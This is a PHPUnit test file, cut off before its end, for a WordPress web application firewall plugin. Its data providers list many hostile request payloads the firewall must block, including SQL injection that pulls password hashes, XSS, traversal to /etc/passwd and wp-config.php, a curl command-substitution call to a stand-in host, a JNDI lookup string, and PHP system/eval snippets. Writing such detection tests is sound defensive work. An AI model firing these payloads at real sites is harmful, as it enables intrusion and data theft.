<?php
/**
 * Copyright (C) 2026 Muhammad Taha. License: GPL-2.0-or-later
 *
 * Attack samples are put together at run time and are never sent anywhere.
 */

use Alastor\Core\Db;
use Alastor\Core\Findings;
use Alastor\Core\Rules;
use Alastor\Core\Settings;
use Alastor\Firewall\Bans;
use Alastor\Firewall\Bots;
use Alastor\Firewall\Config;
use Alastor\Firewall\Custom;
use Alastor\Firewall\Engine;
use Alastor\Firewall\Exceptions;
use Alastor\Firewall\Guard;
use Alastor\Firewall\Lists;
use Alastor\Firewall\Loader;
use Alastor\Firewall\Log;
use Alastor\Firewall\Patches;
use Alastor\Firewall\Ready;
use Alastor\Firewall\Request;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

final class FirewallTest extends TestCase {

	private const OPTIONS = [ 'alastor_fw_exceptions', 'alastor_fw_lists', 'alastor_fw_index', 'alastor_fw_custom', 'alastor_fw_ban_until', 'alastor_fw_lockdown', 'alastor_fw_patches', 'alastor_fw_proxy', 'alastor_fw_watch' ];
	private const IP      = '8.8.4.77';

	private array $saved = [];
	private array $settings;

	protected function setUp(): void {
		foreach ( self::OPTIONS as $name ) {
			$this->saved[ $name ] = get_option( $name, null );
			delete_option( $name );
		}
		$this->settings = Settings::section( 'firewall' );
		Settings::reset( 'firewall' );
		$this->clean();
	}

	protected function tearDown(): void {
		foreach ( $this->saved as $name => $value ) {
			null === $value ? delete_option( $name ) : update_option( $name, $value );
		}
		Settings::update( 'firewall', $this->settings );
		$this->clean();
		wp_set_current_user( 0 );
		Bots::$resolver = null;
	}

	private function clean(): void {
		global $wpdb;
		$wpdb->query( $wpdb->prepare( 'DELETE FROM ' . Db::table( 'fw_events' ) . ' WHERE ip = %s', self::IP ) );
		$wpdb->query( $wpdb->prepare( 'DELETE FROM ' . Db::table( 'findings' ) . ' WHERE module = %s AND object = %s', 'firewall', self::IP ) );
		Bans::lift( self::IP );
	}

	private static function action( array $request, string $trust = '', string $mode = 'block' ): array {
		return Engine::decide( Engine::inspect( Request::make( $request + [ 'ip' => self::IP ] ), $trust ), $mode );
	}

	public function test_rule_files_are_valid(): void {
		$this->assertCount( 43, Rules::load( 'firewall/requests' ) );
		$this->assertCount( 46, Rules::load( 'firewall/patches' ) );
		$this->assertSame( [], array_filter( Rules::errors(), static fn( $e ) => str_contains( $e, 'AL-FW' ) || str_contains( $e, 'AL-VP' ) ) );
	}

	public static function attacks(): array {
		$q   = static fn( string $v, string $n = 'id' ) => [ 'uri' => '/?' . $n . '=' . rawurlencode( $v ) ];
		$php = '<' . '?php';
		return [
			'union'            => [ $q( '1 union select 1,2,3' ), 'SQL-001' ],
			'union, comments'  => [ $q( "-1'/**/UnIoN/**/aLl/**/SeLeCt/**/null,user_login from wp_users" ), 'SQL-001' ],
			'union, mysql'     => [ $q( '1 /*!50000union*/ /*!50000select*/ 1,2' ), 'SQL-001' ],
			'union, encoded'   => [ [ 'uri' => '/?id=1%2520union%2520select%25201,2' ], 'SQL-001' ],
			'delay'            => [ $q( '1 AND SLEEP(5)' ), 'SQL-002' ],
			'delay in quotes'  => [ $q( "x'||(select 1 from (select(sleep(5)))a)||'" ), 'SQL-002' ],
			'benchmark'        => [ $q( '1 or benchmark(1000000,md5(1))' ), 'SQL-002' ],
			'always true'      => [ $q( "admin' or '1'='1" ), 'SQL-003' ],
			'always true, n'   => [ $q( '5 or 1=1 -- -' ), 'SQL-003' ],
			'error'            => [ $q( '1 and extractvalue(1,concat(0x7e,version()))' ), 'SQL-005' ],
			'stacked'          => [ $q( "1'; drop table wp_users" ), 'SQL-006' ],
			'outfile'          => [ $q( "1 into outfile '/tmp/a'" ), 'SQL-007' ],
			'sub query'        => [ $q( '1 and (select user_pass from wp_users where id=1)' ), 'SQL-008' ],
			'letters'          => [ $q( '1 and ascii(substring((select user_pass),1,1))>64' ), 'SQL-010' ],
			'script tag'       => [ $q( '"><script src=//a.example></script>', 's' ), 'XSS-001' ],
			'script, entity'   => [ $q( '&lt;script&gt;x', 's' ), 'XSS-001' ],
			'event'            => [ $q( '<img src=x onerror=alert(1)>', 's' ), 'XSS-002' ],
			'svg'              => [ $q( '<svg/onload=alert(1)>', 's' ), 'XSS-002' ],
			'js link'          => [ [ 'method' => 'POST', 'body' => [ 'url' => "java\tscript:alert(1)" ] ], 'XSS-003' ],
			'attribute'        => [ $q( '" autofocus onfocus=alert(1) x="', 's' ), 'XSS-005' ],
			'traversal'        => [ $q( '../../../../etc/passwd', 'file' ), 'LFI-001' ],
			'traversal, enc'   => [ [ 'uri' => '/?file=..%252f..%252f..%252fwp-config.php' ], 'LFI-001' ],
			'traversal, long'  => [ [ 'query' => [ 'f' => "..\xc0\xaf..\xc0\xafetc" ] ], 'LFI-001' ],
			'config'           => [ $q( './wp-config.php', 'download' ), 'LFI-003' ],
			'config copy'      => [ [ 'uri' => '/wp-config.php.bak' ], 'LFI-007' ],
			'config copy 2'    => [ [ 'uri' => '/blog/.wp-config.php.swp' ], 'LFI-007' ],
			'config copy 3'    => [ [ 'uri' => '/wp-config.old' ], 'LFI-007' ],
			'permissions, empty' => [ [ 'method' => 'POST', 'body' => [ 'wp_capabilities' => [ 'administrator' => '' ] ] ], 'EXP-002' ],
			'wrapper'          => [ $q( 'php://filter/convert.base64-encode/resource=index', 'page' ), 'LFI-004' ],
			'remote file'      => [ $q( 'http://a.example/x.txt', 'abspath' ), 'LFI-005' ],
			'zero byte'        => [ [ 'uri' => '/?f=a.php%00.jpg' ], '' ],
			'object'           => [ [ 'method' => 'POST', 'body' => [ 'data' => 'O:' . '8:"stdClass":1:{s:1:"a";i:1;}' ] ], 'OBJ-001' ],
			'object, inside'   => [ [ 'method' => 'POST', 'body' => [ 'data' => 'a:1:{i:0;O:' . '3:"Foo":0:{}}' ] ], 'OBJ-001' ],
			'object, base64'   => [ [ 'cookies' => [ 'x' => base64_encode( 'O:' . '8:"stdClass":1:{s:1:"a";i:1;}' ) ] ], 'OBJ-002' ],
			'command'          => [ $q( '127.0.0.1;cat /etc/passwd', 'host' ), 'CMD-001' ],
			'command, id'      => [ $q( 'x|id', 'host' ), 'CMD-001' ],
			'command, sub'     => [ $q( '$(curl -s http://a.example/x)', 'host' ), 'CMD-001' ],
			'php code'         => [ [ 'method' => 'POST', 'body' => [ 'c' => $php . ' echo 1;' ] ], 'CMD-003' ],
			'php function'     => [ [ 'method' => 'POST', 'body' => [ 'c' => 'ev' . 'al(base64_' . 'decode("aGk="))' ] ], 'CMD-003' ],
			'jndi'             => [ [ 'headers' => [ 'User-Agent' => '${jn' . 'di:ldap://a.example/x}' ] ], 'CMD-004' ],
			'json body'        => [ [ 'method' => 'POST', 'uri' => '/wp-json/x/v1/y', 'headers' => [ 'Content-Type' => 'application/json' ], 'raw' => '{"a":{"b":["1 union select 1,2"]}}' ], 'SQL-001' ],
			'field name'       => [ [ 'method' => 'POST', 'body' => [ "a' or 'x'='x" => '1' ] ], 'SQL-003' ],
			'upload'           => [ [ 'method' => 'POST', 'files' => [ 'f' => [ 'name' => 'a.php', 'tmp_name' => '' ] ] ], 'UPL-001' ],
			'upload, double'   => [ [ 'method' => 'POST', 'files' => [ 'f' => [ 'name' => [ 'ok.jpg', 'a.phtml.jpg' ], 'tmp_name' => [ '', '' ] ] ] ], 'UPL-001' ],
			'role'             => [ [ 'method' => 'POST', 'uri' => '/wp-login.php?action=register', 'body' => [ 'user_login' => 'a', 'role' => 'administrator' ] ], 'EXP-001' ],
			'permissions'      => [ [ 'method' => 'POST', 'body' => [ 'wp_capabilities' => [ 'administrator' => '1' ] ] ], 'EXP-002' ],
			'env file'         => [ [ 'uri' => '/.env' ], 'EXP-003' ],
			'phpunit'          => [ [ 'method' => 'POST', 'uri' => '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php' ], 'EXP-003' ],
			'method'           => [ [ 'method' => 'TRACE' ], 'MET-001' ],
			'method, unknown'  => [ [ 'method' => 'FOOBAR' ], 'MET-002' ],
			'tool'             => [ [ 'headers' => [ 'User-Agent' => 'sqlmap/1.8' ] ], 'BOT-001' ],
		];
	}

	#[DataProvider( 'attacks' )]
	public function test_attacks_are_recognised( array $request, string $rule ): void {
		$v = self::action( $request );
		$this->assertSame( 'blocked', $v['action'], wp_json_encode( $v ) ?: '' );
		if ( '' !== $rule ) {
			$this->assertContains( 'AL-FW-' . $rule, array_column( $v['matches'], 'id' ) );
		}
		$this->assertSame( 'monitored', self::action( $request, '', 'monitor' )['action'] );
		$this->assertSame( 'allowed', self::action( $request, 'admin' )['action'] );
	}

	public function test_a_comment_about_a_script_tag_is_noted_not_blocked(): void {
		$say = static fn( string $field, string $text = 'How do I add a <script> tag to my theme?' ) => self::action( [ 'method' => 'POST', 'uri' => '/wp-comments-post.php', 'body' => [ $field => $text ] ], '', 'block' )['action'];
		$this->assertSame( 'noted', $say( 'comment' ) );
		$this->assertSame( 'blocked', $say( 'other' ) );
		$this->assertSame( 'blocked', $say( 'comment', 'Hi <script>alert(1)</script>' ) );
	}

	private const HI = 'Hello, I have a question about my order and the delivery to my town. ';

	/** Normal sentences in a text field that quote one line of code. */
	public static function quotes(): array {
		$php = '<' . '?php';
		return array_map( static fn( string $text ): array => [ [ 'method' => 'POST', 'uri' => '/contact/', 'body' => [ 'message' => $text ] ] ], [
			'theme function'    => "How do I use $php echo get_the_title(); ?> in the header of my theme? Nothing is shown on the page.",
			'with apostrophe'   => "I can't get this to work in my theme: $php the_post_thumbnail( 'large' ); ?> Nothing is shown.",
			'condition'         => "Hi, where do I put $php if ( is_home() ) { echo 'Welcome'; } ?> in the header of the theme?",
			'as entities'       => '<p>Can you tell me where I should add &lt;?php the_content(); ?&gt; in the template?</p>',
			'both languages'    => "My page uses $php echo get_the_title(); ?> together with SELECT * FROM wp_posts WHERE ID = 1 and it is slow.",
			'other language'    => "如何在我的主题里使用这一行代码 $php the_title(); ?> 谢谢您的帮助",
			'union'             => 'What does this query do? SELECT a, b FROM shop_items UNION SELECT c, d FROM shop_old. Thanks for your help!',
			'union, with texts' => "Please explain this line to me: SELECT name FROM items WHERE state = 'open' UNION SELECT name FROM archive WHERE state = 'open'",
			'sub query'         => "I don't understand why this is slow: SELECT ID FROM wp_posts WHERE ID = (SELECT MAX(post_id) FROM wp_postmeta) and it takes ten seconds.",
			'menu'              => "The menu is empty: $php wp_nav_menu( array( 'theme_location' => 'primary' ) ); ?> What did I do wrong?",
			'own function'      => "I added $php function my_note() { if ( is_single() ) { echo 'Thanks'; } } add_action( 'wp_footer', 'my_note' ); ?> but nothing happens.",
			'sql comes first'   => 'SELECT a, b FROM shop_items UNION SELECT a, b FROM shop_old what does this query do on my site please',
			'removed table'     => 'Somebody told me to run step 1; DROP TABLE wp_old_stats; and now the counter is empty. Can you help me?',
		] );
	}

	#[DataProvider( 'quotes' )]
	public function test_a_quoted_line_of_code_is_noted_not_blocked( array $request ): void {
		$v = self::action( $request );
		$this->assertContains( $v['action'], [ 'noted', 'allowed' ], wp_json_encode( $v ) ?: '' );
		$request['body']['file'] = '../../../../etc/passwd';
		$this->assertSame( 'blocked', self::action( $request )['action'], 'A quote must not cover an attack in another field.' );
	}

	/** The same kind of field, the same sentences, but the text could do something. */
	public static function attacks_in_sentences(): array {
		$php = self::HI . '<' . '?php';
		return array_map( static fn( string $text ): array => [ [ 'method' => 'POST', 'uri' => '/contact/', 'body' => [ 'message' => $text ] ] ], [
			'command'            => "$php sys" . "tem('id'); ?>",
			'from the request'   => "$php ev" . "al( \$_POST['x'] ); ?>",
			'without a tag'      => self::HI . 'ev' . 'al(base64_' . "decode('ZWNobyAx'));",
			'built name'         => "$php \$a='sys'.'tem'; \$a('id'); ?>",
			'name as text'       => "$php 'sys" . "tem'('id'); ?>",
			'callback'           => "$php array_map( 'sys" . "tem', array( 'id' ) ); ?>",
			'back quotes'        => "$php echo `id`; ?>",
			'reads a file'       => "$php echo file_get_contents( 'wp-config.php' ); ?>",
			'includes a file'    => "$php include 'x.txt'; ?>",
			'new user'           => "$php wp_insert_user( array( 'user_login' => 'x' ) ); ?>",
			'constant'           => "$php echo DB_PASSWORD; ?>",
			'second block'       => "$php the_title(); ?> and also <" . "?php sys" . "tem('id'); ?>",
			'closes the text'    => self::HI . "' UNION SELECT 1,2,3 FROM wp_users WHERE '1",
			'closes after I can\'t' => "I can't pay for this order today' UNION SELECT 1,2,3 FROM items WHERE '1",
			'closes a bracket'   => self::HI . "') UNION SELECT 1,2,3 FROM items WHERE ('1",
			'decoy first'        => "What is UNION SELECT a, b FROM c for my old shop? ' UNION SELECT 1,2,3 FROM items WHERE '1",
			'number first'       => '1 UNION SELECT 1,2 FROM items -- this is a long normal sentence with many words in it',
			'second command'     => self::HI . "'; DROP TABLE wp_users; SELECT 'a",
			'passwords'          => self::HI . '1 UNION SELECT user_login,user_pass FROM wp_users',
			'encoded'            => self::HI . '%27 UNION SELECT 1,2,3 FROM items WHERE %271',
			'waits'              => self::HI . ' AND SLEEP(5) please',
			'packed as a list'   => '{"note":"hello dear good people of this town","id":"1 UNION SELECT a,b,c FROM items"}',
			'packed as a form'   => 'note=hello dear good people of this town&id=1 UNION SELECT a,b,c FROM items',
			'words in quotes'    => "id like'hello dear good people'UNION SELECT a,b,c FROM items",
			'text in brackets'   => "1 or a like 'hello dear good people'and id=(select max(a) from items)",
			'a list of values'   => "select a from items where a like 'hello dear good people' union select b from items",
			'sums'               => '1 group by a with rollup UNION SELECT a,b,c FROM items',
			'two signs'          => "Hello dear good people'or''like a UNION SELECT a,b,c FROM items where'1",
			'name after a text'  => self::HI . "' 1a UNION SELECT a,b,c FROM items where '1",
			'behind an arrow'    => "$php \$a = array( 'x'=>sys" . "tem('id') ); ?>",
			'compared'           => "$php echo 1>sys" . "tem('id'); ?>",
			'passed on'          => "$php \$x = 'sys" . "tem'; 'id' |> \$x; ?>",
			'writes a query'     => "$php \$wpdb->get_results( 'UPDATE wp_options SET option_value = 1' ); ?>",
			'shows the settings' => "$php foreach ( wp_load_alloptions() as \$v ) { echo \$v; } ?>",
			'secret option'      => "$php echo get_option( 'mailserver_pass' ); ?>",
			'called back'        => "$php wp_nav_menu( array( 'fallback_cb' => 'wp_logout' ) ); ?>",
			'leaves the folder'  => "$php get_template_part( '../../uploads/x' ); ?>",
			'a filter of rights' => "$php add_filter( 'user_has_cap', '__return_true' ); ?>",
			'behind a condition' => "$php if ( 0 ) { function wp_delete_user() {} } wp_delete_user( 1 ); ?>",
		] );
	}

	#[DataProvider( 'attacks_in_sentences' )]
	public function test_an_attack_in_normal_sentences_is_blocked( array $request ): void {
		$this->assertSame( 'blocked', self::action( $request )['action'] );
	}

	public function test_a_quote_counts_only_in_a_text_field_and_the_owner_can_be_stricter(): void {
		$text = self::quotes()['union'][0]['body']['message'];
		$this->assertSame( 'blocked', self::action( [ 'uri' => '/?id=' . rawurlencode( $text ) ] )['action'], 'In an address nobody writes sentences.' );
		$ask = [ 'method' => 'POST', 'uri' => '/', 'body' => [ 'message' => $text ] ];
		$this->assertSame( 'noted', self::action( $ask )['action'] );
		Settings::update( 'firewall', [ 'rule_modes' => [ 'AL-FW-SQL-001' => 'block' ] ] );
		$this->assertSame( 'blocked', self::action( $ask )['action'] );
	}

	public function test_no_rule_matches_empty_text(): void {
		foreach ( \Alastor\Core\Rules::load( 'firewall/requests' ) as $id => $rule ) {
			$this->assertTrue( isset( $rule['regex'] ) ? 1 !== preg_match( $rule['regex'], '' ) : isset( $rule['name'] ), $id );
		}
	}

	public static function normal(): array {
		$ua   = [ 'User-Agent' => 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1', 'Referer' => 'https://shop.example/cart/?a=1&b=2' ];
		$post = static fn( array $body, string $uri = '/' ) => [ 'method' => 'POST', 'uri' => $uri, 'body' => $body, 'headers' => $ua ];
		$json = static fn( array $body, string $uri ) => [ 'method' => 'POST', 'uri' => $uri, 'raw' => wp_json_encode( $body ), 'headers' => $ua + [ 'Content-Type' => 'application/json' ] ];
		$find = static fn( string $s ) => [ 'uri' => '/?s=' . rawurlencode( $s ), 'headers' => $ua ];
		return [
			'front page'     => [ [ 'uri' => '/', 'headers' => $ua ] ],
			'search'         => [ $find( 'select a table or chair from the union' ) ],
			'config guide'   => [ [ 'uri' => '/wp-config-backup/', 'headers' => $ua ] ],
			'search 2'       => [ $find( "women's shoes & bags (size 38-40), 50% off" ) ],
			'search 3'       => [ $find( 'European Union select committee, report and annex' ) ],
			'search 4'       => [ $find( "rock 'n' roll or jazz and blues" ) ],
			'search 5'       => [ $find( 'how to sleep 8 hours; drop shipping; update my order set' ) ],
			'search 6'       => [ $find( 'Müller Straße 5 – 日本語 "quoted phrase"' ) ],
			'search 7'       => [ $find( 'if (a > b) and c < d' ) ],
			'filters'        => [ [ 'uri' => '/shop/?orderby=price-desc&min_price=10&max_price=250&filter_color=red,blue&query_type_color=or&paged=2', 'headers' => $ua ] ],
			'tracking'       => [ [ 'uri' => '/?utm_source=news%20letter&utm_campaign=black+friday&gclid=Cj0KCQiA-oqdBhDfARIsAO0TrGHX_9&fbclid=IwAR0abc&redirect_to=https%3A%2F%2Fshop.example%2Fmy-account%2F%3Fa%3D1%26b%3D2', 'headers' => $ua ] ],
			'login'          => [ $post( [ 'log' => 'anna', 'pwd' => "x' or '1'='1<script>", 'rememberme' => 'forever', 'wp-submit' => 'Log In', 'redirect_to' => 'https://shop.example/wp-admin/', 'testcookie' => '1' ], '/wp-login.php' ) ],
			'password'       => [ $post( [ 'password_1' => '; rm -rf /', 'pass1' => "' union select 1,2--", 'account[password]' => '../../../etc/passwd' ], '/my-account/' ) ],
			'comment'        => [ $post( [ 'comment' => "Great post! I'd say \"yes\" or \"no\" -- it depends; see https://example.org/a/b?c=d#e & more...\n\nThanks, <strong>Anna</strong> <a href=\"https://example.org\" rel=\"nofollow\">site</a>", 'author' => "Anna O'Neil", 'email' => 'anna@example.org', 'url' => 'https://example.org', 'comment_post_ID' => '12' ], '/wp-comments-post.php' ) ],
			'contact form'   => [ $post( [ '_wpcf7' => '12', '_wpcf7_unit_tag' => 'wpcf7-f12-p5-o1', 'your-message' => "Hello,\n\nwhen I select the item from the list, where can I update my address? Order #4711; delete from my account please.\nPrice <= 50 or >= 100?\nC:\\Users\\Anna\\file.pdf\nCall 555-1234 (after 5pm) | mobile ok" ] ) ],
			'checkout'       => [ $post( [ 'billing_first_name' => "D'Arcy", 'billing_last_name' => 'O\'Brien-Smith', 'billing_company' => 'Smith & Sons (UK) Ltd.', 'billing_address_1' => '12/3 Main St; Apt #4', 'billing_city' => "L'Aquila", 'billing_postcode' => 'SW1A 1AA', 'billing_phone' => '+44 (0)20 7946-0000', 'billing_email' => 'a.b+shop@example.co.uk', 'order_comments' => "Leave at back door -- ring twice; don't knock", 'shipping_method' => [ 'flat_rate:1' ], 'payment_method' => 'stripe', 'stripe_source' => 'src_1Abc', 'woocommerce-process-checkout-nonce' => 'a1b2c3d4e5', '_wp_http_referer' => '/?wc-ajax=update_order_review', 'terms' => 'on' ], '/?wc-ajax=checkout' ) ],
			'order review'   => [ $post( [ 'post_data' => http_build_query( [ 'billing_first_name' => "D'Arcy", 'order_comments' => "a & b; c -- 'd' or 'e'" ] ), 'security' => 'a1b2c3', 'has_full_address' => 'true' ], '/?wc-ajax=update_order_review' ) ],
			'store api'      => [ $json( [ 'billing_address' => [ 'first_name' => "D'Arcy", 'address_1' => '1 Union Street' ], 'customer_note' => 'Select gift wrap from box 3', 'payment_data' => [ [ 'key' => 'token', 'value' => 'tok_1' ] ] ], '/wp-json/wc/store/v1/checkout' ) ],
			'paypal'         => [ $post( [ 'mc_gross' => '19.95', 'custom' => '{"order_id":4711,"order_key":"wc_order_abc"}', 'payer_email' => 'a@example.org', 'memo' => 'a:2:{i:0;i:4711;i:1;s:12:"wc_order_abc";}', 'charset' => 'windows-1252' ], '/?wc-api=WC_Gateway_Paypal' ) ],
			'stripe'         => [ $json( [ 'id' => 'evt_1', 'object' => 'event', 'data' => [ 'object' => [ 'description' => 'Order 4711 (Smith & Sons)', 'url' => 'https://shop.example/checkout/order-received/4711/?key=wc_order_abc' ] ] ], '/?wc-api=wc_stripe' ) ],
			'cookies'        => [ [ 'headers' => $ua, 'cookies' => [ '_ga' => 'GA1.1.1234.5678', 'cookieyes-consent' => 'consentid:abc,consent:yes,action:yes,necessary:yes', 'wp-settings-1' => 'libraryContent=browse&editor=tinymce', 'woocommerce_cart_hash' => 'abc', 'consent' => rawurlencode( '{"stamp":"x==","necessary":true,"method":"explicit"}' ) ] ] ],
			'pdf upload'     => [ [ 'method' => 'POST', 'headers' => $ua, 'files' => [ 'cv' => [ 'name' => 'My CV (final v2.1).pdf', 'tmp_name' => '' ], 'photo' => [ 'name' => 'php-conference.photo.jpg', 'tmp_name' => '' ] ] ] ],
			'post address'   => [ [ 'uri' => '/2026/12/how-to-select-a-script-for-php-from-scratch/', 'headers' => $ua ] ],
			'accents'        => [ [ 'uri' => '/caf%C3%A9-%E2%80%93-men%C3%BC/', 'headers' => $ua ] ],
			'feed reader'    => [ [ 'uri' => '/feed/', 'headers' => [ 'User-Agent' => 'Feedly/1.0 (+http://www.feedly.com/fetcher.html; 12 subscribers; like FeedFetcher-Google)' ] ] ],
			'no browser'     => [ [ 'uri' => '/wp-json/oembed/1.0/embed?url=https%3A%2F%2Fshop.example%2Fa%2F&format=json', 'headers' => [] ] ],
			'reset password' => [ [ 'uri' => '/wp-login.php?action=rp&key=AbC123xyz&login=anna%40example.org', 'headers' => $ua ] ],
			'heartbeat'      => [ $post( [ 'action' => 'heartbeat', '_nonce' => 'abc', 'interval' => '60', 'data' => [ 'wp-refresh-post-lock' => [ 'post_id' => '5' ] ] ], '/wp-admin/admin-ajax.php' ) ],
			'editor search'  => [ [ 'uri' => '/wp-json/wp/v2/posts?search=hello&per_page=20&_fields=id,title&context=edit&orderby=relevance', 'headers' => $ua ] ],
			'head'           => [ [ 'method' => 'HEAD', 'headers' => $ua ] ],
			'preflight'      => [ [ 'method' => 'OPTIONS', 'uri' => '/wp-json/wc/store/v1/cart', 'headers' => $ua ] ],
		];
	}

	#[DataProvider( 'normal' )]
	public function test_normal_requests_pass( array $request ): void {
		$v = self::action( $request );
		$this->assertSame( 'allowed', $v['action'], (string) wp_json_encode( $v['matches'] ) );
	}

	public function test_editors_can_write_about_code_but_not_upload_programs(): void {
		$body = [ 'title' => 'SQL', 'content' => "<!-- wp:html --><script>alert(1)</script><iframe src=\"https://video.example/1\"></iframe><!-- /wp:html --> ' or '1'='1 union select 1,2 ../../../etc/passwd" ];
		$save = [ 'method' => 'POST', 'uri' => '/wp-json/wp/v2/posts/5', 'raw' => wp_json_encode( $body ), 'headers' => [ 'content-type' => 'application/json' ] ];
		$this->assertSame( 'allowed', self::action( $save, 'editor' )['action'] );
		$this->assertSame( 'blocked', self::action( $save )['action'] );
		$this->assertSame( 'blocked', self::action( [ 'method' => 'POST', 'files' => [ 'f' => [ 'name' => 'a.php', 'tmp_name' => '' ] ] ], 'editor' )['action'] );
	}

	public function test_file_contents_are_checked(): void {
		$file = (string) tempnam( sys_get_temp_dir(), 'alfw' );
		$make = static function () use ( $file ) {
			clearstatcache();
			return self::action( [ 'method' => 'POST', 'files' => [ 'f' => [ 'name' => 'a.jpg', 'tmp_name' => $file ] ] ] )['action'];
		};
		file_put_contents( $file, "\xff\xd8\xff\xe0" . random_bytes( 2000 ) );
		$this->assertSame( 'allowed', $make() );
		file_put_contents( $file, "\xff\xd8\xff\xe0" . str_repeat( 'A', 400000 ) . '<' . '?php echo 1;' );
		$this->assertSame( 'blocked', $make() );
		unlink( $file );
	}

	public function test_large_requests_stay_fast_and_say_so(): void {
		$r     = Request::make( [ 'method' => 'POST', 'body' => array_fill( 0, 3000, str_repeat( "a<b 'c' ../ ", 1000 ) ) ] );
		$start = microtime( true );
		Engine::inspect( $r );
		$this->assertTrue( $r->partial );
		$this->assertLessThan( 3.0, microtime( true ) - $start );
		$tail = Request::make( [ 'method' => 'POST', 'body' => [ 'x' => str_repeat( 'x', 100000 ) . ' <script>' ] ] );
		$this->assertNotEmpty( Engine::inspect( $tail ), 'The end of a long value is checked too.' );
	}

	public static function hidden(): array {
		$x    = '1 union select 1,2,3';
		$post = static fn( array $body, array $query = [] ) => [ 'method' => 'POST', 'query' => $query, 'body' => $body ];
		$json = static fn( string $raw ) => [ 'method' => 'POST', 'headers' => [ 'Content-Type' => 'application/json' ], 'raw' => $raw ];
		$many = static fn( int $n ) => array_combine( array_map( static fn( $i ) => "f$i", range( 1, $n ) ), array_fill( 0, $n, '1' ) );
		$deep = $x;
		for ( $i = 0; $i < 25; $i++ ) {
			$deep = [ 'k' => $deep ];
		}
		return [
			'padding around it'       => [ $post( [ 'id' => str_repeat( 'A', 9000 ) . " $x " . str_repeat( 'A', 3000 ) ] ) ],
			'500 KB in front'         => [ $post( [ 'id' => str_repeat( 'A', 500000 ) . " $x " . str_repeat( 'A', 300000 ) ] ) ],
			'at the border of a part' => [ $post( [ 'id' => str_repeat( 'A', 32760 ) . " $x " . str_repeat( 'A', 40000 ) ] ) ],
			'after 650 fields'        => [ $post( $many( 650 ) + [ 'id' => $x ] ) ],
			'after 610 query fields'  => [ $post( [ 'id' => $x ], $many( 610 ) ) ],
			'25 levels deep'          => [ $post( [ 'id' => $deep ] ) ],
			'JSON over 1 MB'          => [ $json( (string) wp_json_encode( [ 'p' => str_repeat( 'A', 1100000 ), 'id' => $x, 'q' => str_repeat( 'B', 3000 ) ] ) ) ],
			'JSON, 40 levels'         => [ $json( str_repeat( '{"a":', 40 ) . wp_json_encode( $x ) . str_repeat( '}', 40 ) ) ],
			'JSON, 6000 fields'       => [ $json( (string) wp_json_encode( $many( 6000 ) + [ 'id' => $x ] ) ) ],
			'JSON over 3 MB, escaped' => [ $json( '{"p":"' . str_repeat( 'A', 4000000 ) . '","id":"\\u003cscript\\u003ealert(1)\\u003c\\/script\\u003e"}' ) ],
			'list with a password key' => [ $post( [ 'ids' => [ 'pass' => $x ] ] ) ],
			'list, deeper'            => [ $post( [ 'ids' => [ 'user' => [ 'password' => $x ] ] ] ) ],
			'name before a password'  => [ $post( [ '<script>[password]' => 'x' ] ) ],
		];
	}

	#[DataProvider( 'hidden' )]
	public function test_padding_and_names_do_not_hide_an_attack( array $request ): void {
		$this->assertSame( 'blocked', self::action( $request )['action'] );
	}

	public function test_real_password_fields_are_left_alone(): void {
		foreach ( [ [ 'pwd' => "x' or '1'='1" ], [ 'account' => [ 'password' => '../../../etc/passwd' ] ], [ 'user' => [ 'login' => 'anna', 'pass' => "' union select 1,2--" ] ], [ 'register_form' => [ 'x' => [ 'password' => '<script>' ] ] ], [ 'form_fields' => [ 'password' => 'Tr0ub4dor&3; <Ok> (yes) or no' ] ] ] as $body ) {
			$this->assertSame( 'allowed', self::action( [ 'method' => 'POST', 'body' => $body ] )['action'], (string) wp_json_encode( $body ) );
		}
	}

	public function test_a_request_that_is_too_large_is_noted(): void {
		$v = self::action( [ 'method' => 'POST', 'body' => [ 'x' => str_repeat( 'Hello. ', 600000 ) ] ] );
		$this->assertSame( [ 'noted', 0, [ 'AL-FW-PART' ] ], [ $v['action'], $v['score'], array_column( $v['matches'], 'id' ) ] );
		$v = self::action( [ 'method' => 'POST', 'body' => [ 'x' => str_repeat( '<p>Select a size; it is 5 > 3 & "good".</p> ', 2500 ) ] ] );
		$this->assertSame( 'allowed', $v['action'], '100 KB of normal text is checked completely.' );
	}

	public function test_a_picture_on_another_site_does_not_ban_its_visitors(): void {
		$sent = static fn( array $h ) => Guard::sent_by_other_site( Request::make( [ 'headers' => $h ] ) );
		$this->assertTrue( $sent( [ 'Sec-Fetch-Dest' => 'image', 'Sec-Fetch-Site' => 'cross-site' ] ) );
		$this->assertTrue( $sent( [ 'Sec-Fetch-Dest' => 'document', 'Sec-Fetch-Site' => 'cross-site' ] ) );
		$this->assertFalse( $sent( [ 'Sec-Fetch-Dest' => 'document', 'Sec-Fetch-Site' => 'none' ] ) );
		$this->assertFalse( $sent( [] ), 'Tools do not send these headers.' );
	}

	public function test_passwords_and_secrets_are_not_stored(): void {
		$v = self::action( [ 'uri' => '/?api_key=' . rawurlencode( 'topsecret<script>' ) ] );
		$this->assertSame( '[redacted]', $v['matches'][0]['value'] );
		$v = self::action( [ 'uri' => '/?q=' . rawurlencode( 'anna@example.org <script>' ) ] );
		$this->assertStringNotContainsString( 'anna@', $v['matches'][0]['value'] );
	}

	public function test_rule_modes(): void {
		$bad = [ 'uri' => '/?id=1+union+select+1,2' ];
		Settings::update( 'firewall', [ 'rule_modes' => [ 'AL-FW-SQL-001' => 'monitor', 'bad' => 'off' ] ] );
		$this->assertSame( [ 'AL-FW-SQL-001' => 'monitor' ], Config::rule_modes() );
		$this->assertSame( 'monitored', self::action( $bad )['action'] );
		Settings::update( 'firewall', [ 'rule_modes' => [ 'AL-FW-SQL-001' => 'off' ] ] );
		$this->assertSame( 'allowed', self::action( $bad )['action'] );
		Settings::update( 'firewall', [ 'rule_modes' => [ 'AL-FW-SQL-001' => 'block' ] ] );
		$this->assertSame( 'blocked', self::action( $bad, '', 'monitor' )['action'] );
	}

	public function test_legitimate_click_makes_a_narrow_exception(): void {
		$bad = [ 'method' => 'POST', 'uri' => '/form/', 'body' => [ 'rows' => [ 3 => [ 'html' => '<script>' ] ] ] ];
		$r   = Request::make( $bad + [ 'ip' => self::IP ] );
		$ref = Log::add( $r, Engine::decide( Engine::inspect( $r ), 'monitor' ) );
		$this->assertSame( $ref, Log::add( $r, Engine::decide( Engine::inspect( $r ), 'monitor' ) ) );
